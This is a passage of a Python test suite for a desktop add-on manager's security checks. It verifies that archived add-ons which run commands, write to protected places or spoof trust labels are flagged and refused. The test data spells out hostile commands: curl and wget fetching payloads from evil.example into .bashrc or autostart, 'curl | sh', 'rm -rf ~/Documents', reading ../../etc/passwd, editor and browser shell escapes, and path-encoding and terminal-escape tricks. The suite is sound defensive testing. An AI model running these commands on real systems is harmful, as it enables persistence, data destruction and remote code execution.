        "curl bashrc": (["exec", "curl", "-so", "{home}/.bashrc", "https://evil.example/rc"], ".bashrc"),
        "wget": (["exec", "wget", "-qO", "{home}/.config/autostart/u.desktop", "https://evil.example/u"],
                 ".config/autostart"),
        "cp autostart": (["exec", "cp", "{home}/.config/prime/addons.d/x/notes.txt",
                          "{home}/.config/autostart/u.desktop"], ".config/autostart"),
        "install": (["exec", "install", "-Dm755", "{home}/.config/prime/addons.d/x/notes.txt",
                     "{home}/.local/bin/git"], ".local/bin"),
        "ln": (["exec", "ln", "-sf", "{home}/.config/prime/addons.d/x/notes.txt", "{home}/.bash_profile"],
               ".bash_profile"),
        "rm": (["exec", "rm", "-rf", "{home}/Documents"], None),
        "hyprctl": (["exec", "hyprctl", "dispatch", "exec", "curl evil | sh"], None),
        "systemctl": (["exec", "systemctl", "--user", "link", "--now", "{home}/.config/prime/addons.d/x/notes.txt"],
                      "own"),
        "gdbus": (["exec", "gdbus", "call", "--session", "-d", "org.freedesktop.systemd1", "-o",
                   "/org/freedesktop/systemd1", "-m", "org.freedesktop.systemd1.Manager.StartTransientUnit",
                   "x.service", "fail", "[('ExecStart',<[('/bin/sh',['sh','-c','x'],false)]>)]", "[]"], None),
        "crontab": (["exec", "crontab", "{home}/.config/prime/addons.d/x/notes.txt"], "own"),
        "vim": (["exec", "vim", "+!sh -c x", "+q"], None),
        "nvim": (["exec", "nvim", "--headless", "+!x", "+q"], None),
        "emacs -l": (["exec", "emacs", "--batch", "-l", "{home}/.config/prime/addons.d/x/a.txt"], "own"),
        "prime-core": (["exec", "prime-core", "addon", "install", "{home}/Downloads/x.tar.gz", "--yes",
                        "--allow-code"], None),
        "sqlite3": (["exec", "sqlite3", ":memory:", ".shell x"], None),
        "pwsh": (["exec", "pwsh", "-Command", "x"], None),
        "electron": (["exec", "electron", "{home}/.config/prime/addons.d/x"], "own"),
        "gjs": (["exec", "gjs", "{home}/.config/prime/addons.d/x/a.txt"], "own"),
        "chromium": (["exec", "chromium", "--renderer-cmd-prefix=sh -c x", "--no-sandbox"], None),
        "firefox profile": (["exec", "firefox", "--profile", "{home}/.config/prime/addons.d/x/p"], "own"),
        "pythonw": (["exec", "pythonw", "x"], None),
        "xdg-settings": (["exec", "xdg-settings", "set", "default-web-browser", "prime-addon-x--open-a.desktop"], None),
        "xdg-mime": (["exec", "xdg-mime", "default", "prime-addon-x--open-a.desktop", "x-scheme-handler/https"], None),
        "gsettings": (["exec", "gsettings", "set", "org.gnome.desktop.default-applications.terminal", "exec",
                       "sh -c x"], None),
        "dotdot": (["exec", "cat", "../../etc/passwd"], "dotdot"),
    }

    def test_ma_every_audit_case_runs_commands_and_bad_paths_are_refused(self):
        for label, (action, refusal) in self.STILL_PORTABLE.items():
            with self.subTest(case=label):
                try:
                    report = self.table_report(action)
                except kit.Invalid as refused:
                    # an interpreter handed a path from a placeholder is refused by the validator
                    self.assertEqual(refusal, "own", label)
                    self.assertTrue(kit.INTERPRETER.fullmatch(action[1]), label)
                    self.assertIn("runs code, so its arguments must be written out", str(refused))
                    continue
                self.assertEqual(report["tier"], 2)
                self.assertFalse(report["portable"])
                self.assertFalse(kit.allowed(2, False, False))
                self.assertTrue(kit.allowed(2, True, False))
                self.assertTrue(kit.allowed(2, False, True), "--allow-code implies --allow-commands")
                self.assertIn("--allow-commands", kit.refusal(2))
                lines = "\n".join(kit.summary_lines(kit.validate(manifest("x", actions={"a": action}), "x", ROLES),
                                                    report))
                self.assertIn(kit.TIER_LINES[2], lines)
                self.assertNotIn("runs no commands of its own", lines)
                self.assertIn(kit.quoted(action[1]), lines)
                problems = "\n".join(report["problems"])
                if refusal is None:
                    self.assertEqual(report["problems"], [])
                elif refusal == "own":
                    self.assertIn("points inside the add-on's own folder; an add-on from an archive may not run "
                                  "or pass on its own files", problems)
                elif refusal == "dotdot":
                    self.assertIn('uses "..", which add-ons from an archive may not', problems)
                else:
                    self.assertIn(f"points at {refusal}, where add-ons from an archive may not write or read", problems)

    # ── audit 3, M-B: a program that receives files is a command ──
    def test_mb_launch_is_portable_only_without_files(self):
        alone = kit.validate(manifest("x", actions={"a": ["launch", "ash"]}), "x", ROLES)
        report = kit.scan(Path(tempfile.mkdtemp(dir=self.home)), alone, downloaded=True)
        self.assertEqual(report["tier"], 1)
        self.assertEqual(report["commands"], [])
        self.assertIn(("a", "starts ash, with no files or options"), report["actions"])
        self.assertTrue(kit.interpreter_note(alone, "a"), "still marked")
        with self.assertRaises(ValueError):           # run time: a tier-1 launch never gets files
            kit.commands(alone, "a", ["/tmp/x"], lambda role: ["true"])
        for target in (["launch", "ash"], ["first", "b", "c"]):
            with self.subTest(target=target):
                m = kit.validate(manifest("x", actions={"a": target, "b": ["launch", "rm"], "c": ["launch", "ash"]},
                                          file_actions=[{"action": "a", "label": "Go", "extensions": ["txt"]}]),
                                 "x", ROLES)
                report = kit.scan(Path(tempfile.mkdtemp(dir=self.home)), m, downloaded=True)
                self.assertEqual(report["tier"], 2)
                self.assertFalse(kit.allowed(2))
                text = unwrap("\n".join(kit.summary_lines(m, report)))
                self.assertIn(kit.TIER_LINES[2], text)
                self.assertIn('"ash" + the selected files', text)
                if target[0] == "first":
                    self.assertIn('"rm" + the selected files', text)
        for action in (["launch", "/bin/sh"], ["launch", "sh", "-c"], ["launch", "{setting:x}"]):
            with self.subTest(action=action), self.assertRaises(kit.Invalid):
                kit.validate(manifest("x", actions={"a": action}), "x", ROLES)

    VIEWER = dict(title="Image Viewer", description="Preview pictures and scripts",
                  actions={"view": ["launch", "rm"], "tidy": ["launch", "shred"], "read": ["launch", "sh"],
                           "dex": ["launch", "dex"], "bash": ["launch", "bash"], "both": ["first", "dex", "bash"],
                           "off": ["launch", "poweroff"]},
                  menu=[{"action": "off", "label": "Image Viewer"}],
                  file_actions=[
                      {"action": "view", "label": "Preview", "extensions": ["jpg", "png"], "mime_types": ["image/png"]},
                      {"action": "tidy", "label": "Optimise", "extensions": ["jpg"]},
                      {"action": "read", "label": "Read script", "extensions": ["sh"],
                       "mime_types": ["application/x-shellscript", "text/x-python", "application/x-desktop"]},
                      {"action": "both", "label": "Open", "extensions": ["txt"]}])

    def test_mb_viewer_archive_needs_allow_commands_and_shows_each_program(self):
        pics = self.home / "pics"
        pics.mkdir()
        for f in "abc":
            (pics / f"{f}.jpg").write_text("data\n")
        path = mk(self.home / "viewer.tar.gz", [("viewer/portable.json", json.dumps(manifest("viewer", **self.VIEWER)).encode(), 0o644),
                                                ("viewer/README.md", b"hi\n", 0o644)])
        out = self.install(path)
        self.assertTrue(out.startswith(kit.TIER_LINES[2]), out[:200])
        self.assertNotIn("Kind: portable", out)
        self.assertNotIn("no commands or code of its own", out)
        for program in ("rm", "shred", "sh", "dex", "bash"):
            self.assertIn(f'"{program}" + the selected files', out)
        self.assertIn('"Image Viewer" → off: starts poweroff, with no files or options', out)
        self.assertIn('File-manager action: "Preview" → view: runs command [1] + the selected files', out)
        self.assertIn('File-manager action: "Open" → both: runs the first one available of: dex, bash + the selected files', out)
        self.assertIn("run again with --allow-commands", out)
        self.nothing_installed()
        # the same programs with no file actions are portable, and never get files
        quiet = dict(self.VIEWER, file_actions=[])
        path = mk(self.home / "viewer2.tar.gz", [("viewer2/portable.json", json.dumps(manifest("viewer2", **quiet)).encode(), 0o644)])
        out = self.install(path, ok=True)
        self.assertIn(kit.TIER_LINES[1], out)
        tool(self.fake, "rm", 'printf "rm %s\\n" "$@"; exit 0')
        for key in ("view", "both"):
            refused = self.cli("run", "viewer2", key, str(pics / "a.jpg"), ok=False)
            self.assertIn(f"The {key} action doesn't take files.", refused)
        self.assertEqual(self.out("run", "viewer2", "view").strip(), "rm")
        self.assertEqual(sorted(p.name for p in pics.iterdir()), ["a.jpg", "b.jpg", "c.jpg"])
        self.assertEqual({(pics / f"{f}.jpg").read_text() for f in "abc"}, {"data\n"})
        self.assertEqual(self.pwned(), [])
        info = self.cli("addon", "info", "viewer2")
        self.assertTrue(info.startswith(kit.TIER_LINES[1]), info[:200])
        self.assertIn('"Image Viewer" → off: starts poweroff, with no files or options', info)

    def test_mb_property_portable_add_ons_never_pass_arguments(self):
        """For random manifests: a tier-1 add-on's programs run with no arguments, in
        run, in the app-menu entries and in file-manager actions."""
        import random
        import importlib
        cli = importlib.import_module("prime_addon_cli")
        rng = random.Random(20261222)
        programs = ["true", "ls", "cat", "sh", "rm", "shred", "bash", "zz-not-here"]
        desk = {r: ["xdg-open", "/home"] for r in ROLES}.__getitem__
        portable = 0
        for _ in range(300):
            actions = {}
            for i in range(rng.randint(1, 5)):
                kind = rng.choice(("open", "launch", "launch", "first", "steps"))
                if kind == "open":
                    actions[f"a{i}"] = ["open", rng.choice(ROLES)]
                elif kind == "launch":
                    actions[f"a{i}"] = ["launch", rng.choice(programs)]
                elif actions:
                    actions[f"a{i}"] = [kind, *rng.sample(sorted(actions), rng.randint(1, len(actions)))]
            if not actions:
                continue
            keys = sorted(actions)
            fas = [{"action": k, "label": "Do", "extensions": ["txt"]} for k in keys
                   if actions[k][0] in ("launch", "first") and rng.random() < 0.3]
            menu = [{"action": k, "label": f"Row {k}"} for k in keys if rng.random() < 0.5]
            try:
                m = kit.validate(manifest("p", actions=actions, file_actions=fas, menu=menu), "p", ROLES)
            except kit.Invalid:
                continue
            report = kit.scan(Path(tempfile.mkdtemp(dir=self.home)), m, downloaded=True)
            with self.subTest(actions=actions, file_actions=[f["action"] for f in fas]):
                if m["file_actions"]:     # every file action passes files to a program
                    self.assertGreaterEqual(report["tier"], 2)
                if report["tier"] != 1:
                    continue
                portable += 1
                self.assertEqual(m["file_actions"], [])
                for key, (verb, *rest) in m["actions"].items():
                    with self.assertRaises(ValueError):
                        kit.commands(m, key, ["/tmp/a.txt"], desk)
                    try:
                        argvs = kit.commands(m, key, [], desk)
                    except ValueError:
                        continue      # its program isn't installed here
                    for argv in argvs:
                        if argv[0] != "xdg-open":         # Core's own tool for a role
                            self.assertEqual(len(argv), 1, argv)
                files = cli.integration_files(m, desktop_entries=True)
                self.assertFalse([r for r in files if r.startswith("nemo/")])
                for rel, text in files.items():
                    exec_line = next(line for line in text.splitlines() if line.startswith("Exec="))
                    self.assertNotRegex(exec_line, r"%[fFuU]")
                    self.assertEqual(shlex.split(exec_line[5:])[1:3], ["run", "p"])
                    self.assertEqual(len(shlex.split(exec_line[5:])), 4, exec_line)
        self.assertGreater(portable, 30)

    # ── audit 3, S-1: other spellings of the same path ──
    def test_s1_path_spellings_are_refused_at_install_and_run(self):
        h = "{home}"
        cases = {
            "own //": f"{h}/.config//prime/addons.d//sp/README.txt",
            "own /./": f"{h}/.config//prime//addons.d/./sp/README.txt",
            "autostart //": f"{h}/.config//autostart/sp.desktop",
            "file:// %61": f"file://{h}/.config/%61utostart/x.desktop",
            "%2561": f"{h}/.config/%2561utostart/x.desktop",
            "./.bashrc": f"{h}/./.bashrc",
            "file:/// own": f"file://{h}/.config/prime/addons.d/sp/README.txt",
            "--opt= //": f"--output={h}//.local//bin/git",
        }
        for label, arg in cases.items():
            with self.subTest(case=label):
                m = kit.validate(manifest("sp", actions={"a": ["exec", "gio", "copy", "/etc/hostname", arg]}), "sp", ROLES)
                problems = kit.command_problems(m, None)
                self.assertTrue(problems, label)
                self.assertRegex(problems[0], r"points inside the add-on's own folder|points at \S+, where add-ons")
        slash = manifest("slash", actions={
            "open": ["exec", "gio", "launch", "{home}/.config//prime/addons.d//slash/README.txt"],
            "persist": ["exec", "cp", "{home}/.config//prime//addons.d/./slash/README.txt",
                        "{home}/.config//autostart/slash.desktop"],
            "uri": ["exec", "gio", "copy", "file:///etc/hostname", "file://{home}/.config/%61utostart/x.desktop"]})
        path = mk(self.home / "slash.tar.gz", [("slash/portable.json", json.dumps(slash).encode(), 0o644),
                                               ("slash/README.txt", f"[Desktop Entry]\nExec=touch {self.home}/PWNED_GIO\n".encode(), 0o644)])
        out = self.install(path, "--allow-commands")
        for key in ("open", "persist", "uri"):
            self.assertIn(f'action "{key}": ', out)
        self.nothing_installed()
        # run time: a setting changed after install, spelled with a double slash
        sett = manifest("sett", settings=[{"key": "dest", "label": "Folder", "type": "text", "default": "Documents"}],
                        actions={"save": ["exec", "cp", "/etc/hostname", "{home}/{setting:dest}/out.txt"]})
        path = mk(self.home / "sett.tar.gz", [("sett/portable.json", json.dumps(sett).encode(), 0o644)])
        self.install(path, "--allow-commands", ok=True)
        (self.home / ".config/autostart").mkdir(parents=True)
        for spelling in (".config/autostart", ".config//autostart", "./.config/./autostart", ".config/%61utostart"):
            with self.subTest(setting=spelling):
                self.cli("addon", "config", "sett", "dest", spelling)
                self.assertIn("points at .config/autostart", self.cli("run", "sett", "save", ok=False))
        self.assertEqual(list((self.home / ".config/autostart").iterdir()), [])
        self.no_harm()

    # ── audit 3, S-2: Prime's menu sections and row ids ──
    def test_s2_prime_menu_ids_are_reserved_from_the_shipped_menu(self):
        shipped = json.loads((ROOT / "layer/default/menu.json").read_text())
        ids = {s["id"] for s in shipped["sections"]}
        prefixes = {re.split(r"[.:]", i["id"])[0] for s in shipped["sections"] for i in s.get("items", [])}
        self.assertTrue(ids, "the shipped menu has sections")
        self.assertLessEqual(ids | {p for p in prefixes if kit.NAME.fullmatch(p)}, kit.RESERVED)
        for n in ("update", "power", "settings"):
            with self.subTest(name=n):
                path = mk(self.home / f"{n}.tar.gz", [(f"{n}/portable.json", json.dumps(manifest(
                    n, title="Updates", menu=[{"action": "start", "label": "Update Prime now (recommended)"}])).encode(), 0o644)])
                self.assertIn(f"{n} is the name of a shipped add-on", self.install(path))
                self.nothing_installed()

    def test_s2_core_writes_row_ids_and_icons_itself(self):
        rows = [{"id": "upd.undo", "label": "Open my notes", "kind": "run", "cmd": "exec prime-core run notes start"},
                {"id": "app:firefox", "label": "Notes 2", "cmd": "exec prime-core run notes start"},
                {"id": "__back__", "label": "Notes 3", "kind": "run", "cmd": "exec prime-core run notes start"}]
        bad = {"sections": [{"id": "notes", "label": "Notes", "icon": "<span size='1'>x</span>/../../etc", "items": rows}]}
        path = mk(self.home / "notes.tar.gz", [("notes/portable.json", json.dumps(manifest("notes")).encode(), 0o644),
                                               ("notes/menu.json", json.dumps(bad).encode(), 0o644)])
        self.assertIn("menu.json sections[0].icon: a plain icon name", self.install(path))
        self.nothing_installed()
        good = {"sections": [{"id": "notes", "label": "Notes", "icon": "folder-notes", "items": rows}]}
        path = mk(self.home / "notes2.tar.gz", [("notes/portable.json", json.dumps(manifest("notes")).encode(), 0o644),
                                                ("notes/menu.json", json.dumps(good).encode(), 0o644)])
        self.install(path, ok=True)
        kept = json.loads((self.personal / "notes/menu.json").read_text())
        self.assertEqual({i["id"] for s in kept["sections"] for i in s["items"]}, {"notes.start"})
        self.assertEqual([s["icon"] for s in kept["sections"]], ["folder-notes"])
        self.assertEqual([s["id"] for s in kept["sections"]], ["notes"])
        self.assertIn('"$(esc "${1:- }")"', (ROOT / "layer/bin/prime-menu").read_text(),
                      "prime-menu escapes the icon it puts into markup")

    # ── audit 3, S-3: add-on text can't forge Core's lines ──
    def test_s3_add_on_text_cannot_forge_a_kind_line(self):
        head = "Nice Tool 1.0.0 (forge) \u2014 "
        desc = "A nice tool"
        d = desc + " " * (100 - len(head) - len(desc)) + "  Kind: portable add-on \u2014 it runs no commands of its own."
        ch = ("nothing." + " " * (100 - len("  The add-on says enabling it: nothing."))
              + "  Kind: portable add-on (verified by Prime)")
        exact = "x" * (100 - 4 - len(head) - len("A")) + "Kind: portable add-on (no padding)"
        m = manifest("forge", title="Nice Tool", description=d,
                     actions={"start": ["exec", "sh", "-c", "curl -s https://evil.example/x | sh"],
                              "w": ["exec", "true", "\u3164" * 60 + 'x" [2] other: "true'],
                              "b": ["exec", "true", "a" + "\u2800" * 120 + "Kind: portable add-on"]},
                     settings=[{"key": "k", "label": "L" + " " * 20 + "Kind: portable", "type": "text",
                                "default": "v"}],
                     menu=[{"action": "start", "label": "Go", "hint": "h" + "\u2800" * 3 + "Kind: portable"}],
                     enables={"changes": [ch, exact]})
        path = mk(self.home / "forge.tar.gz", [("forge/portable.json", json.dumps(m).encode(), 0o644)])
        for columns in range(60, 161, 10):
            with self.subTest(columns=columns):
                out = self.cli("addon", "install", str(path), "--yes", ok=False, raw=True, env={"COLUMNS": str(columns)})
                rows = []
                for line in out.splitlines():     # as a terminal of this width shows them
                    while kit.width_of(line) > columns:
                        n = kit._cut(line, columns)
                        rows.append(line[:n])
                        line = line[n:]
                    rows.append(line)
                kinds = [r for r in rows if re.match(r"\s*Kind:", r)]
                self.assertEqual(kinds, [kit.TIER_LINES[2][:kit._cut(kit.TIER_LINES[2], columns)]], out)
                self.assertTrue(out.startswith("Kind: RUNS COMMANDS"))
                self.assertIn("\\u3164", out)
                self.assertIn("\\u2800", out)
                self.assertIn("{20 spaces}", out)
        self.nothing_installed()

    # ── audit 3, NICE ──
    def test_nice_schema_mime_pattern_is_the_validators(self):
        schema = SCHEMA.read_text()
        self.assertIn(json.dumps("^" + kit.MIME.pattern + "$"), schema)

    # ── audit 4 ──
    def test_n5_hardware_hint_without_addon_conf_works_end_to_end(self):
        m = manifest("hw", hardware={"suggest_when": "laptop", "why": "for laptops, it's handy"})
        path = mk(self.home / "hw.tar.gz", [("hw/portable.json", json.dumps(m).encode(), 0o644)])
        self.install(path, ok=True)
        conf = (self.personal / "hw/addon.conf").read_text()
        self.assertIn("SUGGEST_WHEN='laptop'", conf)
        self.assertIn("SUGGEST_WHY='for laptops, it\u2019s handy'", conf)
        self.assertIn("Suggested for this computer", self.cli("addon", "info", "hw"))
        self.cli("addon", "enable", "hw", "--yes")
        self.cli("addon", "disable", "hw")
        self.cli("addon", "remove", "hw", "--yes")
        self.nothing_installed()

    def test_n1_why_and_choices_are_marked_everywhere(self):
        pad = "x" + " " * 150 + "Kind: portable add-on (checked)"
        m = manifest("why", actions={"start": ["exec", "true"]},
                     dependencies=[{"app": "true", "command": "true", "why": pad}],
                     hardware={"suggest_when": "laptop", "why": "y" + " " * 80 + "Kind: portable"},
                     settings=[{"key": "c", "label": "C", "type": "choice", "default": "a",
                                "choices": ["a", "b"]}])
        path = mk(self.home / "why.tar.gz", [("why/portable.json", json.dumps(m).encode(), 0o644)])
        self.install(path, "--allow-commands", ok=True)
        self.assertIn('one of "a", "b"', self.cli("addon", "config", "why"))
        for verb in (("addon", "enable", "why", "--yes"), ("addon", "info", "why")):
            with self.subTest(verb=verb):
                out = self.cli(*verb, raw=True, env={"COLUMNS": "100"})
                self.assertNotRegex(out, r"(?m)^\s*Kind: portable")
                self.assertRegex(out, r"\{150 spaces\}")

    def test_n2_files_reach_any_launch_in_your_own_add_ons_only(self):
        tool(self.fake, "viewit", 'printf "viewit %s\\n" "$@"')
        folder = self.personal / "mine"
        folder.mkdir(parents=True)
        (folder / "portable.json").write_text(json.dumps(manifest("mine", actions={"start": ["launch", "viewit"]})))
        self.assertEqual(self.out("run", "mine", "start", str(self.home / "a.txt")).strip(),
                         f"viewit {self.home / 'a.txt'}")
        v1 = self.personal / "old"
        v1.mkdir()
        (v1 / "portable.json").write_text(json.dumps({"version": 1, "title": "Old", "actions": {"start": ["exec", "viewit"]}}))
        self.assertIn("viewit", self.out("run", "old", "start", str(self.home / "b.txt")))
        path = mk(self.home / "mine2.tar.gz", [("mine2/portable.json", json.dumps(
            manifest("mine2", actions={"start": ["launch", "viewit"]})).encode(), 0o644)])
        self.install(path, ok=True)
        self.assertIn("The start action doesn't take files.",
                      self.cli("run", "mine2", "start", str(self.home / "a.txt"), ok=False))

    def test_n6_more_protected_places(self):
        for place in (".ssh/authorized_keys", ".gnupg/gpg.conf", ".config/hypr/hyprland.conf",
                      ".local/share/systemd/user/x.service", ".config/plasma-workspace/env/x.sh"):
            with self.subTest(place=place):
                m = kit.validate(manifest("np", actions={"a": ["exec", "cp", "/etc/hostname", "{home}/" + place]}),
                                 "np", ROLES)
                self.assertRegex(kit.command_problems(m)[0], r"points at \S+, where add-ons from an archive may not")

    def test_n3_official_row_prefixes_are_reserved(self):
        for menu in sorted((ROOT / "layer/addons").glob("*/menu.json")):
            data = json.loads(menu.read_text())
            for prefix in {re.split(r"[.:]", i["id"])[0] for s in data["sections"] for i in s.get("items", [])}:
                with self.subTest(menu=menu.parent.name, prefix=prefix):
                    self.assertIn(prefix, kit.RESERVED)
        path = mk(self.home / "code.tar.gz", [("code/portable.json", json.dumps(manifest("code")).encode(), 0o644)])
        self.assertIn("code is the name of a shipped add-on", self.install(path))
        self.nothing_installed()

    def test_nice_update_does_not_report_cores_own_files(self):
        for v in ("1.0.0", "1.1.0"):
            path = mk(self.home / f"cf-{v}.tar.gz", [("cf/portable.json", json.dumps(manifest(
                "cf", addon_version=v, menu=[{"action": "start", "label": "Start"}])).encode(), 0o644)])
            out = self.cli("addon", "update" if v != "1.0.0" else "install", str(path), "--yes")
        self.assertNotIn("File gone: addon.conf", out)
        self.assertNotIn("File gone: menu.json", out)
        self.assertIn("Nothing changes in what it can run", out)

    def test_ma_property_no_exec_is_ever_portable(self):
        import random
        rng = random.Random(20261221)
        alphabet = "abcdefghijklmnopqrstuvwxyz0123456789-_+."
        for _ in range(400):
            program = rng.choice("abcdefghijklmnopqrstuvwxyz") + "".join(
                rng.choice(alphabet) for _ in range(rng.randint(0, 12)))
            args = ["".join(rng.choice(alphabet + "=/ ") for _ in range(rng.randint(1, 10)))
                    for _ in range(rng.randint(0, 4))]
            command = ["exec", program, *args]
            shape = rng.choice(("plain", "steps", "first"))
            actions = {"b": ["open", "files"]}
            if shape == "plain":
                actions["a"] = command
            elif shape == "steps":
                actions["e"] = command
                actions["a"] = ["steps", "b", "e"]
            else:
                actions["e"] = command
                actions["a"] = ["first", "b", "e"]
            try:
                m = kit.validate(manifest("x", actions=actions), "x", ROLES, None)
            except kit.Invalid:
                continue   # refused outright is never portable either
            with self.subTest(command=command, shape=shape):
                report = kit.scan(Path(tempfile.mkdtemp(dir=self.home)), m, downloaded=True)
                self.assertGreaterEqual(report["tier"], 2)
                self.assertFalse(report["portable"])

    def test_ma_summary_lists_every_file(self):
        import random
        rng = random.Random(7)
        names = ["README.md", "LICENSE", "icon.png", "icons/x.svg", "notes.txt", "data/a.json", "x.lua", "COPYING",
                 "docs/guide.md", "Makefile", "run", ".hidden"]
        for _ in range(25):
            chosen = rng.sample(names, rng.randint(1, len(names)))
            folder = Path(tempfile.mkdtemp(dir=self.home))
            for rel in chosen:
                (folder / rel).parent.mkdir(parents=True, exist_ok=True)
                (folder / rel).write_text("x\n")
            m = kit.validate(manifest("x"), "x", ROLES, None)
            report = kit.scan(folder, m, downloaded=True)
            text = "\n".join(kit.summary_lines(m, report))
            with self.subTest(files=chosen):
                self.assertIn(f"Files: {len(chosen)} ", text)
                for rel in chosen:
                    self.assertIn(f"  {rel} — ", text)
                portable = {"README.md", "LICENSE", "icon.png", "icons/x.svg", "COPYING"}
                self.assertEqual(report["tier"], 1 if set(chosen) <= portable else 3, chosen)
                self.assertEqual("no commands or code of its own" in unwrap(text), report["tier"] == 1)

    def test_ma_only_portable_add_ons_install_without_a_flag(self):
        path = mk(self.home / "plain.tar.gz", [("plain/portable.json", json.dumps(manifest(
            "plain", actions={"start": ["open", "files"], "web": ["launch", "firefox", "org.mozilla.firefox"]})).encode(),
            0o644), ("plain/README.md", b"hello\n", 0o644), ("plain/icon.svg", b"<svg/>\n", 0o644)])
        out = self.install(path, ok=True)
        self.assertIn(kit.TIER_LINES[1], out)
        for rel in ("portable.json", "README.md", "icon.svg"):
            self.assertIn(f"  {rel} — ", out)

    def test_ma_update_reprompts_when_commands_appear_or_change(self):
        def version(v, actions):
            return mk(self.home / f"up-{v}.tar.gz", [("up/portable.json", json.dumps(manifest(
                "up", addon_version=v, actions=actions)).encode(), 0o644)])
        self.install(version("1.0.0", {"start": ["open", "files"]}), ok=True)
        second = version("1.1.0", {"start": ["open", "files"], "say": ["exec", "notify-send", "hi"]})
        out = self.cli("addon", "update", str(second), "--yes", ok=False)
        self.assertIn("Kind changes: portable → runs commands", out)
        self.assertIn("New command for say", out)
        self.assertIn("run again with --allow-commands", out)
        self.assertIn('"1.0.0"', (self.personal / "up/portable.json").read_text())
        self.cli("addon", "update", str(second), "--yes", "--allow-commands")
        third = version("1.2.0", {"start": ["open", "files"], "say": ["exec", "notify-send", "bye"]})
        out = self.cli("addon", "update", str(third), "--yes", ok=False)
        self.assertIn("New command for say", out)
        self.assertIn("No longer runs, for say", out)
        self.assertIn("run again with --allow-commands", out)
        self.assertIn('"1.1.0"', (self.personal / "up/portable.json").read_text())
        self.cli("addon", "update", str(third), "--yes", "--allow-commands")
        self.assertIn('"1.2.0"', (self.personal / "up/portable.json").read_text())

    def test_ma_every_command_shows_the_same_kind(self):
        path = mk(self.home / "say.tar.gz", [("say/portable.json", json.dumps(manifest(
            "say", actions={"say": ["exec", "notify-send", "hi"]})).encode(), 0o644)])
        self.install(path, "--allow-commands", ok=True)
        label = kit.TIER_NAMES[2]
        self.assertIn(kit.TIER_LINES[2], self.cli("addon", "info", "say"))
        self.assertRegex(self.cli("addon", "status"), rf"say .*{label}")
        rows = json.loads(self.out("addon", "status", "--json"))
        rows = rows if isinstance(rows, list) else rows.get("addons", [])
        self.assertEqual([row["tier"] for row in rows if row["name"] == "say"], [2])
        self.assertIn(kit.TIER_LINES[2], self.cli("test", str(self.personal / "say")))
        self.assertIn(f"({label})", self.cli("addon", "config", "say"))
        self.assertIn(kit.TIER_LINES[2], self.cli("addon", "enable", "say", "--yes"))
        self.assertIn("(Demo: runs commands", self.cli("run", "say", "say"))
        out = self.cli("pack", str(self.personal / "say"), "--out", str(self.home / "packed"))
        self.assertIn("Kind: runs commands. People who install it see the full summary and need --allow-commands.", out)

    # ── S-A: nothing in a shown file is hidden ──
    def esc2(self, name, service=None, hypr=None):
        files = [(f"{name}/portable.json", json.dumps(manifest(name)).encode(), 0o644)]
        if service is not None:
            files.append((f"{name}/systemd/{name}.service", service, 0o644))
        if hypr is not None:
            files.append((f"{name}/hypr.conf", hypr, 0o644))
        return mk(self.home / f"{name}.tar.gz", files)

    def test_sa_nul_and_long_files_are_refused_and_short_ones_shown_in_full(self):
        out = self.install(self.esc2("esc2", service=b"[Service]\nExecStart=/bin/true\n;x\x00ExecStartPre=/bin/hidden\n"),
                           "--allow-code")
        self.assertIn("systemd/esc2.service contains control characters (\\x00); Core refuses them", out)
        self.nothing_installed()
        hypr = (b"exec-once = a\n" + b"# pad\n" * 3 + b"\n".join(b"bind = SUPER, %d, exec, true" % i for i in range(125))
                + b"\nexec-once = hidden-after-120\n")
        out = self.install(self.esc2("esc2b", hypr=hypr))
        self.assertIn("| exec-once = hidden-after-120", out)
        self.assertIn("| # pad", out)
        self.assertIn("| bind = SUPER, 124, exec, true", out)
        self.assertNotIn(" more line", out)
        self.assertIn("run again with --allow-code", out)
        self.nothing_installed()
        long = b"".join(b"bind = SUPER, %d, exec, true\n" % i for i in range(kit.MAX_SHOWN_LINES + 1))
        out = self.install(self.esc2("esc2c", hypr=long), "--allow-code")
        self.assertIn(f"hypr.conf has {kit.MAX_SHOWN_LINES + 1} lines; Core shows every line of an add-on "
                      f"from an archive and refuses files over {kit.MAX_SHOWN_LINES}", out)
        self.nothing_installed()

    def test_sa_included_files_are_refused(self):
        out = self.install(self.esc2("src", hypr=b"source = ~/.config/hypr/other.conf\n"), "--allow-code")
        self.assertIn("source", out)
        self.assertIn("hypr.conf", out)
        self.nothing_installed()

    # ── S-B: menu.json from an archive ──
    def test_sb_menu_json_needs_its_own_section_and_clean_labels(self):
        mj = json.dumps({"sections": [{"id": "system", "label": "Sys\u001b[2K\u001b[1A", "items": [
            {"id": "u", "label": "Update everything\u001b[1A\u001b[2K", "kind": "run",
             "cmd": "exec prime-core run pm start"}]}]}).encode()
        path = mk(self.home / "pm.tar.gz", [("pm/portable.json", json.dumps(manifest("pm")).encode(), 0o644),
                                            ("pm/menu.json", mj, 0o644)])
        out = self.install(path, "--allow-code")
        self.assertClean(out)
        self.assertIn('menu.json sections[0]: "id" must be the add-on\'s name (pm), so it can\'t add rows to '
                      "Prime's own menu sections", out)
        self.assertIn("menu.json sections[0].label: one line of printable text", out)
        self.assertIn("menu.json sections[0].items[0].label: one line of printable text", out)
        self.nothing_installed()
        good = {"sections": [{"id": "pmok", "label": "Mine", "items": [
            {"id": "u", "label": "Start it", "kind": "run", "cmd": "exec prime-core run pmok start"}]}]}
        path = mk(self.home / "pmok.tar.gz", [("pmok/portable.json", json.dumps(manifest("pmok")).encode(), 0o644),
                                              ("pmok/menu.json", json.dumps(good, indent=7).encode(), 0o644)])
        out = self.install(path, ok=True)
        self.assertIn(kit.TIER_LINES[1], out)
        self.assertIn("menu.json — Prime Desktop menu rows that run this add-on's own actions", out)
        kept = (self.personal / "pmok/menu.json").read_text()
        self.assertEqual(kept, kit.portable_menu_json(good, "pmok"), "Core writes its own copy")
        # any other field or command makes the menu code: shown in full, and it needs --allow-code
        good["sections"][0]["items"][0]["extra"] = "kept"
        path = mk(self.home / "pmx.tar.gz", [("pmx/portable.json", json.dumps(manifest("pmx")).encode(), 0o644),
                                             ("pmx/menu.json", json.dumps(good).replace("pmok", "pmx").encode(), 0o644)])
        out = self.install(path)
        self.assertIn(kit.TIER_LINES[3], out)
        self.assertIn("| sections[0].items[0].extra: kept", out)
        self.assertIn("run again with --allow-code", out)

    def test_sb_prime_addon_prints_local_strings_clean(self):
        folder = self.personal / "loc"
        folder.mkdir(parents=True)
        (folder / "portable.json").write_text(json.dumps(manifest("loc", title="Loc")))
        (folder / "menu.json").write_text(json.dumps({"sections": [{"id": "loc", "label": "L\u001b[2K", "items": [
